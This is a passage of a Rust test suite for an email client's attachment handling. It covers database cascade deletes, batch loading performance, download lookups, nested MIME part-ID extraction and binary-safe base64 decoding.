        email: format!("cascade_{test_suffix}@domaine.fr"),
        provider: "generic".to_string(),
        imap_host: "127.0.0.1".to_string(),
        imap_port: 993,
        smtp_host: "127.0.0.1".to_string(),
        smtp_port: 587,
        auth_type: "password".to_string(),
        signature: "".to_string(),
    })
    .unwrap();

    let email_a = format!("{acc_id}:INBOX:msg-101");
    let email_b = format!("{acc_id}:INBOX:msg-102");
    let email_c = format!("{acc_id}:INBOX:msg-103");

    // 1. Insert 3 emails
    for (eid, subj) in [
        (&email_a, "Mail A"),
        (&email_b, "Mail B"),
        (&email_c, "Mail C"),
    ] {
        conn.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, has_attachments)
             VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Tester', 'test@dom.fr', 'dest@dom.fr', ?3, '2026-11-05 12:00:00', 'Body', 1)",
            params![eid, acc_id, subj],
        ).unwrap();
    }

    // 2. Attachments for Email A (5 attachments: 3 normal, 2 inline)
    for part in 1..=5 {
        let is_inline = if part > 3 { 1 } else { 0 };
        conn.execute(
            "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline)
             VALUES (?1, ?2, ?3, ?4, ?5, 'application/pdf', 1024, ?6)",
            params![
                format!("{email_a}:{part}"),
                email_a,
                acc_id,
                part.to_string(),
                format!("doc_a_{part}.pdf"),
                is_inline,
            ],
        ).unwrap();
    }

    // 3. Attachments for Email B (3 attachments)
    for part in 1..=3 {
        conn.execute(
            "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline)
             VALUES (?1, ?2, ?3, ?4, ?5, 'image/png', 2048, 0)",
            params![
                format!("{email_b}:{part}"),
                email_b,
                acc_id,
                part.to_string(),
                format!("img_b_{part}.png"),
            ],
        ).unwrap();
    }

    // Email C has 0 attachments

    // Verify initial attachment counts
    let count_a: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE email_id = ?1",
            params![email_a],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(count_a, 5, "Email A should have 5 attachments initially");
    let count_b: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE email_id = ?1",
            params![email_b],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(count_b, 3, "Email B should have 3 attachments initially");

    // 4. Test UPDATE safety: Updating email fields must NOT trigger cascade delete
    conn.execute(
        "UPDATE emails SET is_read = 1, is_starred = 1, subject = 'Updated Subject' WHERE id = ?1",
        params![email_a],
    )
    .unwrap();
    let count_a_after_update: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE email_id = ?1",
            params![email_a],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        count_a_after_update, 5,
        "UPDATE on emails must never delete attachments"
    );

    // 5. Test UPSERT / ON CONFLICT safety:
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, has_attachments)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Tester', 'test@dom.fr', 'dest@dom.fr', 'Upserted', '2026-11-05 12:05:00', 'Body2', 1)
         ON CONFLICT(id) DO UPDATE SET subject = excluded.subject",
        params![email_a, acc_id],
    ).unwrap();
    let count_a_after_upsert: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE email_id = ?1",
            params![email_a],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        count_a_after_upsert, 5,
        "ON CONFLICT DO UPDATE on emails must never delete attachments"
    );

    // 6. Test Single Delete Cascade: Delete Email A
    conn.execute("DELETE FROM emails WHERE id = ?1", params![email_a])
        .unwrap();
    let count_a_deleted: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE email_id = ?1",
            params![email_a],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        count_a_deleted, 0,
        "Trigger must purge all attachments of deleted Email A (both regular and inline)"
    );

    // Crucial isolation test: Email B's attachments must remain completely intact!
    let count_b_intact: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE email_id = ?1",
            params![email_b],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        count_b_intact, 3,
        "Deleting Email A must NOT affect Email B attachments"
    );

    // 7. Test Batch Delete Cascade: Create 10 emails with 3 attachments each and delete by account_id
    for i in 10..20 {
        let batch_eid = format!("{acc_id}:INBOX:msg-{i}");
        conn.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, has_attachments)
             VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Tester', 'test@dom.fr', 'dest@dom.fr', 'Batch', '2026-11-05 12:00:00', 'Body', 1)",
            params![batch_eid, acc_id],
        ).unwrap();
        for p in 1..=3 {
            conn.execute(
                "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline)
                 VALUES (?1, ?2, ?3, ?4, 'batch.pdf', 'application/pdf', 500, 0)",
                params![format!("{batch_eid}:{p}"), batch_eid, acc_id, p.to_string()],
            ).unwrap();
        }
    }
    let total_batch_atts: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE account_id = ?1",
            params![acc_id],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        total_batch_atts, 33,
        "Should have 3 (from B) + 30 (from batch) = 33 attachments total"
    );

    // 8. Delete Account Cascade via delete_account_from_db
    delete_account_from_db(&acc_id).expect("delete_account_from_db must succeed");
    let remaining_atts: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE account_id = ?1",
            params![acc_id],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        remaining_atts, 0,
        "All attachments must be purged when account is deleted"
    );
}

#[test]
fn test_m2_challenger_batch_attachment_loading_and_edge_cases() {
    use crate::db_core::{delete_account_from_db, open_db, save_account_to_db, AccountRecord};
    use crate::db_queries::get_threads_page_from_db;
    use rusqlite::params;
    use std::time::Instant;

    let mut conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_m2_chal_batch_{test_suffix}");

    save_account_to_db(&AccountRecord {
        id: acc_id.clone(),
        name: "Challenger Batch Test".to_string(),
        email: format!("batch_{test_suffix}@domaine.fr"),
        provider: "generic".to_string(),
        imap_host: "127.0.0.1".to_string(),
        imap_port: 993,
        smtp_host: "127.0.0.1".to_string(),
        smtp_port: 587,
        auth_type: "password".to_string(),
        signature: "".to_string(),
    })
    .unwrap();

    // 1. Edge Case: Empty folder / zero emails
    let (empty_threads, next_page) = get_threads_page_from_db(&acc_id, "INBOX", "", None)
        .expect("get_threads_page_from_db on empty folder must return Ok");
    assert!(
        empty_threads.is_empty(),
        "Empty folder must return 0 threads"
    );
    assert_eq!(next_page, None, "Empty folder has no next page token");

    // 2. High attachment count (15 attachments on a single email) + negative size edge case
    let multi_att_eid = format!("{acc_id}:INBOX:msg-501");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, has_attachments)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Heavy Sender', 'heavy@dom.fr', 'dest@dom.fr', 'Email With 15 Attachments', '2026-11-05 13:00:00', 'See files', 1)",
        params![multi_att_eid, acc_id],
    ).unwrap();

    for part in 1..=15 {
        let size: i64 = if part == 15 {
            -50
        } else {
            (part * 1024) as i64
        };
        conn.execute(
            "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline)
             VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, 0)",
            params![
                format!("{multi_att_eid}:{part}"),
                multi_att_eid,
                acc_id,
                format!("{:02}", part),
                format!("attachment_{:02}.dat", part),
                "application/octet-stream",
                size,
            ],
        ).unwrap();
    }

    let (threads_multi, _) = get_threads_page_from_db(&acc_id, "INBOX", "", None).unwrap();
    assert_eq!(threads_multi.len(), 1);
    let msg_multi = &threads_multi[0].conversation[0];
    assert_eq!(
        msg_multi.attachments.len(),
        15,
        "Email must have exactly 15 attachments loaded"
    );
    assert_eq!(msg_multi.attachments[0].filename, "attachment_01.dat");
    assert_eq!(msg_multi.attachments[0].size, 1024);
    assert_eq!(msg_multi.attachments[14].filename, "attachment_15.dat");
    assert_eq!(
        msg_multi.attachments[14].size, 0,
        "Negative size in DB must be clamped to 0 safely without underflow"
    );

    // 3. Stress & Performance Test: Large page with 100 emails
    // 50 emails with 0 attachments, 40 emails with 1 attachment, 10 emails with 12 attachments
    // Total: 50*0 + 40*1 + 10*12 = 160 attachments across 100 emails
    {
        let tx = conn.transaction().unwrap();
        for i in 1..=100 {
            let eid = format!("{acc_id}:INBOX:msg-{:04}", 1000 + i);
            let has_att = i > 50;
            let date = format!("2026-11-05 12:{:02}:{:02}", i / 60, i % 60);
            tx.execute(
                "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, has_attachments)
                 VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Sender', 's@dom.fr', 'd@dom.fr', ?3, ?4, 'Body', ?5)",
                params![eid, acc_id, format!("Stress Mail {}", i), date, if has_att { 1 } else { 0 }],
            ).unwrap();

            if i > 50 && i <= 90 {
                tx.execute(
                    "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline)
                     VALUES (?1, ?2, ?3, '2', 'doc.pdf', 'application/pdf', 12345, 0)",
                    params![format!("{eid}:2"), eid, acc_id],
                ).unwrap();
            } else if i > 90 {
                for p in 1..=12 {
                    tx.execute(
                        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline)
                         VALUES (?1, ?2, ?3, ?4, ?5, 'application/pdf', ?6, 0)",
                        params![format!("{eid}:{p}"), eid, acc_id, format!("{:02}", p), format!("report_{p}.pdf"), p * 1000],
                    ).unwrap();
                }
            }
        }
        tx.commit().unwrap();
    }

    // Benchmark batch query execution
    let start = Instant::now();
    let (page_threads, page_token) = get_threads_page_from_db(&acc_id, "INBOX", "", None).unwrap();
    let elapsed = start.elapsed();

    assert_eq!(
        page_threads.len(),
        100,
        "Should return 100 threads on first page"
    );
    assert!(
        page_token.is_some(),
        "There are 101 total emails (1 multi + 100 stress), so next page token must exist"
    );
    assert!(
        elapsed.as_millis() < 200,
        "Batch loading 100 emails and ~160 attachments took {:?}, must be under 200ms",
        elapsed
    );

    // Verify consistency: No attachment cross-contamination
    for thread in &page_threads {
        let msg = &thread.conversation[0];
        let sub = &msg.subject;
        if sub.starts_with("Stress Mail ") {
            let num: usize = sub["Stress Mail ".len()..].parse().unwrap();
            if num <= 50 {
                assert!(
                    msg.attachments.is_empty(),
                    "Email {} should have 0 attachments",
                    num
                );
            } else if num <= 90 {
                assert_eq!(
                    msg.attachments.len(),
                    1,
                    "Email {} should have 1 attachment",
                    num
                );
                assert_eq!(msg.attachments[0].filename, "doc.pdf");
            } else {
                assert_eq!(
                    msg.attachments.len(),
                    12,
                    "Email {} should have 12 attachments",
                    num
                );
            }
        }
    }

    // Teardown
    delete_account_from_db(&acc_id).unwrap();
}

#[tokio::test]
async fn test_m2_challenger_ipc_attachment_download_and_security() {
    use crate::db_core::{delete_account_from_db, open_db, save_account_to_db, AccountRecord};
    use crate::db_queries::get_attachment_location_for_download;
    use crate::gmail::commands::{gmail_download_attachment, read_attachment_from_path};
    use rusqlite::params;

    // 1. Inline prefix tests via gmail_download_attachment
    let valid_b64 = "SGVsbG8gQXVyYU1haWwh";
    let res_inline = gmail_download_attachment(
        "any_acc".to_string(),
        "any_msg".to_string(),
        format!("inline:{valid_b64}"),
    )
    .await
    .expect("Valid inline base64 must decode successfully");
    assert_eq!(res_inline, valid_b64);

    let res_bad = gmail_download_attachment(
        "any_acc".to_string(),
        "any_msg".to_string(),
        "inline:!@#$%^&*()not-base64".to_string(),
    )
    .await;
    assert!(
        res_bad.is_err(),
        "Invalid inline Base64 payload must return Err"
    );

    // 2. Database attachment location lookup edge cases
    let conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_m2_chal_ipc_{test_suffix}");

    save_account_to_db(&AccountRecord {
        id: acc_id.clone(),
        name: "Challenger IPC Test".to_string(),
        email: format!("ipc_{test_suffix}@domaine.fr"),
        provider: "generic".to_string(),
        imap_host: "127.0.0.1".to_string(),
        imap_port: 993,
        smtp_host: "127.0.0.1".to_string(),
        smtp_port: 587,
        auth_type: "password".to_string(),
        signature: "".to_string(),
    })
    .unwrap();

    let email_id = format!("{acc_id}:INBOX:msg-789");
    let att_id = format!("{email_id}:2");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, has_attachments)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'IPC Sender', 'ipc@dom.fr', 'dest@dom.fr', 'IPC Test', '2026-11-05 14:00:00', 'Body', 1)",
        params![email_id, acc_id],
    ).unwrap();

    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, transfer_encoding, is_inline)
         VALUES (?1, ?2, ?3, '2', 'contrat.pdf', 'application/pdf', 9999, 'base64', 0)",
        params![att_id, email_id, acc_id],
    ).unwrap();

    // 2a. Lookup with exact attachment id (Primary Key)
    let loc = get_attachment_location_for_download(&acc_id, &email_id, &att_id)
        .expect("Lookup by attachment id should succeed");
    assert_eq!(loc.0, acc_id);
    assert_eq!(loc.1, "INBOX");
    assert_eq!(loc.2, 789);
    assert_eq!(loc.3, "2");
    assert_eq!(loc.4, "base64");

    // 2b. Lookup in Unified Inbox (account_id = "ALL_ACCOUNTS" or "UNIFIED")
    let loc_all = get_attachment_location_for_download("ALL_ACCOUNTS", &email_id, &att_id)
        .expect("Lookup in ALL_ACCOUNTS should resolve to real account_id");
    assert_eq!(loc_all.0, acc_id);

    let loc_unified = get_attachment_location_for_download("UNIFIED", &email_id, &att_id)
        .expect("Lookup in UNIFIED should resolve to real account_id");
    assert_eq!(loc_unified.0, acc_id);

    // 2c. Fallback for pre-M2 synced messages: if email exists, attachment_id is treated as part_id
    let loc_fallback = get_attachment_location_for_download(&acc_id, &email_id, "2")
        .expect("Fallback for existing email with numeric part_id should succeed");
    assert_eq!(loc_fallback.2, 789);
    assert_eq!(loc_fallback.3, "2");

    // 2d. Non-existent message: must return descriptive Err without panicking
    let res_both_fake = get_attachment_location_for_download(&acc_id, "fake_msg_id", "fake_att_id");
    assert!(
        res_both_fake.is_err(),
        "Non-existent message must return Err"
    );
    assert!(res_both_fake.unwrap_err().contains("introuvable"));

    // 2e. Malformed email ID without ':msg-'
    let malformed_eid = format!("{acc_id}:INBOX:invalid_no_msg_prefix");
    let malformed_att = format!("{malformed_eid}:1");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Tester', 't@d.fr', 'dest@d.fr', 'Bad ID', '2026-11-05 14:00:00', 'B')",
        params![malformed_eid, acc_id],
    ).unwrap();
    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size)
         VALUES (?1, ?2, ?3, '1', 'bad.pdf', 'application/pdf', 100)",
        params![malformed_att, malformed_eid, acc_id],
    ).unwrap();
    let res_bad_eid = get_attachment_location_for_download(&acc_id, &malformed_eid, &malformed_att);
    assert!(
        res_bad_eid.is_err(),
        "Malformed email ID missing ':msg-' must fail gracefully"
    );
    assert!(res_bad_eid.unwrap_err().contains("UID IMAP introuvable"));

    // 2f. Malformed non-numeric UID
    let malformed_uid_eid = format!("{acc_id}:INBOX:msg-notanumber");
    let malformed_uid_att = format!("{malformed_uid_eid}:1");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Tester', 't@d.fr', 'dest@d.fr', 'Bad UID', '2026-11-05 14:00:00', 'B')",
        params![malformed_uid_eid, acc_id],
    ).unwrap();
    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size)
         VALUES (?1, ?2, ?3, '1', 'bad_uid.pdf', 'application/pdf', 100)",
        params![malformed_uid_att, malformed_uid_eid, acc_id],
    ).unwrap();
    let res_bad_uid =
        get_attachment_location_for_download(&acc_id, &malformed_uid_eid, &malformed_uid_att);
    assert!(res_bad_uid.is_err(), "Non-numeric UID must fail gracefully");

    // 3. read_attachment_from_path command security tests
    let res_missing_file =
        read_attachment_from_path("/tmp/non_existent_file_auramail_test_xyz123.bin".to_string())
            .await;
    assert!(res_missing_file.is_err(), "Missing file must return Err");
    assert!(res_missing_file
        .unwrap_err()
        .contains("Fichier introuvable"));

    let res_dir = read_attachment_from_path("/tmp".to_string()).await;
    assert!(res_dir.is_err(), "Directory path must return Err");
    assert!(res_dir.unwrap_err().contains("pas un fichier"));

    // Teardown
    delete_account_from_db(&acc_id).unwrap();
}

#[test]
fn test_challenger_m2_deeply_nested_multipart_and_rfc3501_part_ids() {
    use crate::net_mail::extract_attachments_from_message;

    // Structure à 4 niveaux de profondeur :
    // Root : multipart/mixed
    //   - Part 1 : multipart/related
    //       - Part 1.1 : multipart/alternative
    //           - Part 1.1.1 : text/plain (corps texte ignoré)
    //           - Part 1.1.2 : text/html (corps html ignoré)
    //       - Part 1.2 : image/png (inline, CID = <logo@domain.com>) -> part_id "1.2", is_inline: true
    //   - Part 2 : application/pdf (rapport.pdf, attachment) -> part_id "2", is_inline: false
    //   - Part 3 : multipart/mixed (conteneur imbriqué)
    //       - Part 3.1 : text/csv (data.csv, attachment) -> part_id "3.1", is_inline: false
    //       - Part 3.2 : image/jpeg (photo.jpg, attachment avec CID mais disposition attachment) -> part_id "3.2", is_inline: false
    //   - Part 4 : application/zip (archive.zip, attachment) -> part_id "4", is_inline: false
    let raw_email = concat!(
        "From: challenger@adversarial.org\r\n",
        "To: victim@adversarial.org\r\n",
        "Subject: Nested multipart stress test\r\n",
        "MIME-Version: 1.0\r\n",
        "Content-Type: multipart/mixed; boundary=\"MIXED_TOP\"\r\n",
        "\r\n",
        "--MIXED_TOP\r\n",
        "Content-Type: multipart/related; boundary=\"RELATED_1\"\r\n",
        "\r\n",
        "--RELATED_1\r\n",
        "Content-Type: multipart/alternative; boundary=\"ALT_1\"\r\n",
        "\r\n",
        "--ALT_1\r\n",
        "Content-Type: text/plain; charset=utf-8\r\n",
        "\r\n",
        "Message texte alternatif\r\n",
        "--ALT_1\r\n",
        "Content-Type: text/html; charset=utf-8\r\n",
        "\r\n",
        "<p>Message HTML alternatif</p>\r\n",
        "--ALT_1--\r\n",
        "--RELATED_1\r\n",
        "Content-Type: image/png\r\n",
        "Content-ID: <logo@domain.com>\r\n",
        "Content-Disposition: inline; filename=\"logo.png\"\r\n",
        "Content-Transfer-Encoding: base64\r\n",
        "\r\n",
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==\r\n",
        "--RELATED_1--\r\n",
        "--MIXED_TOP\r\n",
        "Content-Type: application/pdf; name=\"rapport.pdf\"\r\n",
        "Content-Disposition: attachment; filename=\"rapport.pdf\"\r\n",
        "Content-Transfer-Encoding: base64\r\n",
        "\r\n",
        "JVBERi0xLjQKJeLjz9MKMSAwIG9iajw8L1R5cGUvQ2F0YWxvZz4+ZW5kb2JqCg==\r\n",
        "--MIXED_TOP\r\n",
        "Content-Type: multipart/mixed; boundary=\"SUB_MIXED\"\r\n",
        "\r\n",
        "--SUB_MIXED\r\n",
        "Content-Type: text/csv; charset=utf-8\r\n",
        "Content-Disposition: attachment; filename=\"data.csv\"\r\n",
        "Content-Transfer-Encoding: 7bit\r\n",
        "\r\n",
        "id,valeur\r\n1,100\r\n2,200\r\n",
        "--SUB_MIXED\r\n",
        "Content-Type: image/jpeg\r\n",
        "Content-ID: <photo123@domain.com>\r\n",
        "Content-Disposition: attachment; filename=\"photo.jpg\"\r\n",
        "Content-Transfer-Encoding: base64\r\n",
        "\r\n",
        "/9j/4AAQSkZJRgABAQEASABIAAD/2wBDAP//////////////////////////////////////////////////////////////////////////////////////wgALCAABAAEBAREA/8QAFBABAAAAAAAAAAAAAAAAAAAAAP/aAAgBAQABPxA=\r\n",
        "--SUB_MIXED--\r\n",
        "--MIXED_TOP\r\n",
        "Content-Type: application/zip; name=\"archive.zip\"\r\n",
        "Content-Disposition: attachment; filename=\"archive.zip\"\r\n",
        "Content-Transfer-Encoding: base64\r\n",
        "\r\n",
        "UEsDBAoAAAAAAISVFFkAAAAAAAAAAAAAAAABAAkAZmlsZS50eHRVVAUAA//+21V1eAsAAQT1AQAABBQAAABQSwECPwAKAAAAAAISVFFkAAAAAAAAAAAAAAAABAAkACQAAAAAAAAAIIC0gAAAAABmaWxlLnR4dFVUBQAD//7bVXV4CwABBPUBBAAEFAAAAFBLBQYAAAAAAQABAEAAAABaAAAAAAA=\r\n",
        "--MIXED_TOP--\r\n"
    );

    let parsed = mail_parser::MessageParser::default()
        .parse(raw_email.as_bytes())
        .expect("Message analysé avec succès");

    let attachments = extract_attachments_from_message(&parsed);

    assert_eq!(
        attachments.len(),
        5,
        "Exactement 5 pièces doivent être extraites (1 inline + 4 régulières)"
    );

    // Vérification de chaque part_id et métadonnées
    // 1. Image inline sous multipart/related
    let att_logo = attachments
        .iter()
        .find(|a| a.part_id == "1.2")
        .expect("Part 1.2 doit exister");
    assert_eq!(att_logo.filename, "logo.png");
    assert_eq!(att_logo.mime_type, "image/png");
    assert!(
        att_logo.is_inline,
        "1.2 avec disposition inline et CID doit être is_inline = true"
    );
    assert_eq!(att_logo.content_id.as_deref(), Some("logo@domain.com"));

    // 2. Rapport PDF
    let att_pdf = attachments
        .iter()
        .find(|a| a.part_id == "2")
        .expect("Part 2 doit exister");
    assert_eq!(att_pdf.filename, "rapport.pdf");
    assert_eq!(att_pdf.mime_type, "application/pdf");
    assert!(!att_pdf.is_inline);

    // 3. CSV sous sub_mixed
    let att_csv = attachments
        .iter()
        .find(|a| a.part_id == "3.1")
        .expect("Part 3.1 doit exister");
    assert_eq!(att_csv.filename, "data.csv");
    assert_eq!(att_csv.mime_type, "text/csv");
    assert!(!att_csv.is_inline);

    // 4. Photo JPEG sous sub_mixed avec Content-Disposition: attachment
    let att_photo = attachments
        .iter()
        .find(|a| a.part_id == "3.2")
        .expect("Part 3.2 doit exister");
    assert_eq!(att_photo.filename, "photo.jpg");
    assert_eq!(att_photo.mime_type, "image/jpeg");
    assert!(
        !att_photo.is_inline,
        "Même avec un CID, une disposition 'attachment' explicite force is_inline = false"
    );

    // 5. Archive ZIP
    let att_zip = attachments
        .iter()
        .find(|a| a.part_id == "4")
        .expect("Part 4 doit exister");
    assert_eq!(att_zip.filename, "archive.zip");
    assert_eq!(att_zip.mime_type, "application/zip");
    assert!(!att_zip.is_inline);
}

#[test]
fn test_challenger_m2_single_part_and_fallback_filenames_and_encodings() {
    use crate::net_mail::{decode_transfer_encoded_payload, extract_attachments_from_message};

    // 1. Message non-multipart où la racine elle-même est une pièce jointe PDF
    let single_part_email = concat!(
        "From: alice@test.org\r\n",
        "To: bob@test.org\r\n",
        "Subject: Solo PDF\r\n",
        "Content-Type: application/pdf; name=\"solo.pdf\"\r\n",
        "Content-Disposition: attachment; filename=\"solo.pdf\"\r\n",
        "Content-Transfer-Encoding: base64\r\n",
        "\r\n",
        "JVBERi0xLjQKJeLjz9MKMSAwIG9iajw8L1R5cGUvQ2F0YWxvZz4+ZW5kb2JqCg==\r\n"
    );
    let parsed_single = mail_parser::MessageParser::default()
        .parse(single_part_email.as_bytes())
        .unwrap();
    let atts_single = extract_attachments_from_message(&parsed_single);
    assert_eq!(
        atts_single.len(),
        1,
        "Le message non-multipart doit être extrait"
    );
    assert_eq!(
        atts_single[0].part_id, "1",
        "RFC 3501 §6.4.5 stipule le part-id '1' pour message simple"
    );
    assert_eq!(atts_single[0].filename, "solo.pdf");
    assert_eq!(atts_single[0].mime_type, "application/pdf");

    // 2. Pièce jointe sans filename et sans CID dans un multipart : nom généré automatiquement
    let no_filename_email = concat!(
        "From: alice@test.org\r\n",
        "To: bob@test.org\r\n",
        "Subject: No filename\r\n",
        "Content-Type: multipart/mixed; boundary=\"BOUND\"\r\n",
        "\r\n",
        "--BOUND\r\n",
        "Content-Type: text/plain\r\n",
        "\r\n",
        "Texte du corps\r\n",
        "--BOUND\r\n",
        "Content-Type: application/pdf\r\n",
        "Content-Disposition: attachment\r\n",
        "Content-Transfer-Encoding: base64\r\n",
        "\r\n",
        "JVBERi0xLjQKJeLjz9MKMSAwIG9iajw8L1R5cGUvQ2F0YWxvZz4+ZW5kb2JqCg==\r\n",
        "--BOUND--\r\n"
    );
    let parsed_no_filename = mail_parser::MessageParser::default()
        .parse(no_filename_email.as_bytes())
        .unwrap();
    let atts_no_fn = extract_attachments_from_message(&parsed_no_filename);
    assert_eq!(atts_no_fn.len(), 1);
    assert_eq!(atts_no_fn[0].part_id, "2");
    assert_eq!(
        atts_no_fn[0].filename, "piece_jointe_2.pdf",
        "Nom fallback propre basé sur part_id et extension"
    );

    // 3. Pièce jointe sans nom mais avec Content-ID : nom basé sur CID
    let cid_only_email = concat!(
        "From: alice@test.org\r\n",
        "To: bob@test.org\r\n",
        "Subject: CID only\r\n",
        "Content-Type: multipart/related; boundary=\"REL\"\r\n",
        "\r\n",
        "--REL\r\n",
        "Content-Type: text/html\r\n",
        "\r\n",
        "<img src=\"cid:graph_report_2026\"/>\r\n",
        "--REL\r\n",
        "Content-Type: image/png\r\n",
        "Content-ID: <graph_report_2026>\r\n",
        "Content-Disposition: inline\r\n",
        "Content-Transfer-Encoding: base64\r\n",
        "\r\n",
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==\r\n",
        "--REL--\r\n"
    );
    let parsed_cid = mail_parser::MessageParser::default()
        .parse(cid_only_email.as_bytes())
        .unwrap();
    let atts_cid = extract_attachments_from_message(&parsed_cid);
    assert_eq!(atts_cid.len(), 1);
    assert_eq!(atts_cid[0].part_id, "2");
    assert_eq!(
        atts_cid[0].filename, "graph_report_2026.png",
        "Nom déduit du CID nettoyé et de l'extension MIME"
    );

    // 4. Décodage avec encodages non-Base64 / bruts (7bit, 8bit, binary)
    let raw_payload = b"\x00\x01\x02\xFF\xFE\r\nTest payload";
    let decoded_8bit = decode_transfer_encoded_payload(raw_payload, "8bit").unwrap();
    assert_eq!(decoded_8bit, raw_payload.to_vec());

    let decoded_binary = decode_transfer_encoded_payload(raw_payload, "binary").unwrap();
    assert_eq!(decoded_binary, raw_payload.to_vec());

    let decoded_unknown =
        decode_transfer_encoded_payload(raw_payload, "x-custom-transfer").unwrap();
    assert_eq!(decoded_unknown, raw_payload.to_vec());
}

#[test]
fn test_challenger_m2_binary_safety_exhaustive_and_fuzzing() {
    use crate::net_mail::decode_transfer_encoded_payload;
    use base64::Engine as _;

    // 1. Génération d'un gros blob binaire de 64 Ko avec patterns adversariaux
    let mut binary_blob = Vec::with_capacity(65536);
    // Null bytes massifs
    binary_blob.extend(std::iter::repeat(0x00u8).take(1024));
    // Séquence complète 0x00..=0xFF répétée 32 fois
    for _ in 0..32 {
        for b in 0u8..=255u8 {
            binary_blob.push(b);
        }
    }
    // Magic headers
    binary_blob.extend_from_slice(b"%PDF-1.7\r\n\x89PNG\r\n\x1a\nPK\x03\x04\x1f\x8b\x08");
    // UTF-8 multi-octets et émojis
    binary_blob
        .extend_from_slice("🦀 Rust & Tauri 2 — Pièces jointes sécurisées ! 🚀📦".as_bytes());
    // Octets aléatoires pseudo-déterministes (LCG)
    let mut seed = 0x12345678u64;
    for _ in 0..32768 {
        seed = seed
            .wrapping_mul(6364136223846793005)
            .wrapping_add(1442695040888963407);
        binary_blob.push((seed >> 32) as u8);
    }

    // 2. Test Base64 avec différents types de sauts de ligne et espacements
    let b64_std = base64::engine::general_purpose::STANDARD.encode(&binary_blob);

    // a) CRLF toutes les 76 colonnes (MIME standard RFC 2045)
    let mut b64_crlf = String::new();
    for chunk in b64_std.as_bytes().chunks(76) {
        b64_crlf.push_str(std::str::from_utf8(chunk).unwrap());
        b64_crlf.push_str("\r\n");
    }
    let dec_crlf = decode_transfer_encoded_payload(b64_crlf.as_bytes(), "base64").unwrap();
    assert_eq!(
        dec_crlf, binary_blob,
        "Base64 avec CRLF 76 cols doit préserver 100% des octets"
    );

    // b) LF seul toutes les 64 colonnes (variante Unix)
    let mut b64_lf = String::new();
    for chunk in b64_std.as_bytes().chunks(64) {
        b64_lf.push_str(std::str::from_utf8(chunk).unwrap());
        b64_lf.push_str("\n");
    }
    let dec_lf = decode_transfer_encoded_payload(b64_lf.as_bytes(), "base64").unwrap();
    assert_eq!(
        dec_lf, binary_blob,
        "Base64 avec LF seul 64 cols doit préserver 100% des octets"
    );

    // c) Espaces et tabulations parasites
    let mut b64_messy = String::new();
    for (i, ch) in b64_std.chars().enumerate() {
        b64_messy.push(ch);
        if i % 100 == 0 {
            b64_messy.push_str(" \t \r\n ");
        }
    }
    let dec_messy = decode_transfer_encoded_payload(b64_messy.as_bytes(), "base64").unwrap();
    assert_eq!(
        dec_messy, binary_blob,
        "Base64 avec espaces et tabs parasites doit être correctement nettoyé"
    );

    // d) URL-safe Base64
    let b64_url = base64::engine::general_purpose::URL_SAFE.encode(&binary_blob);
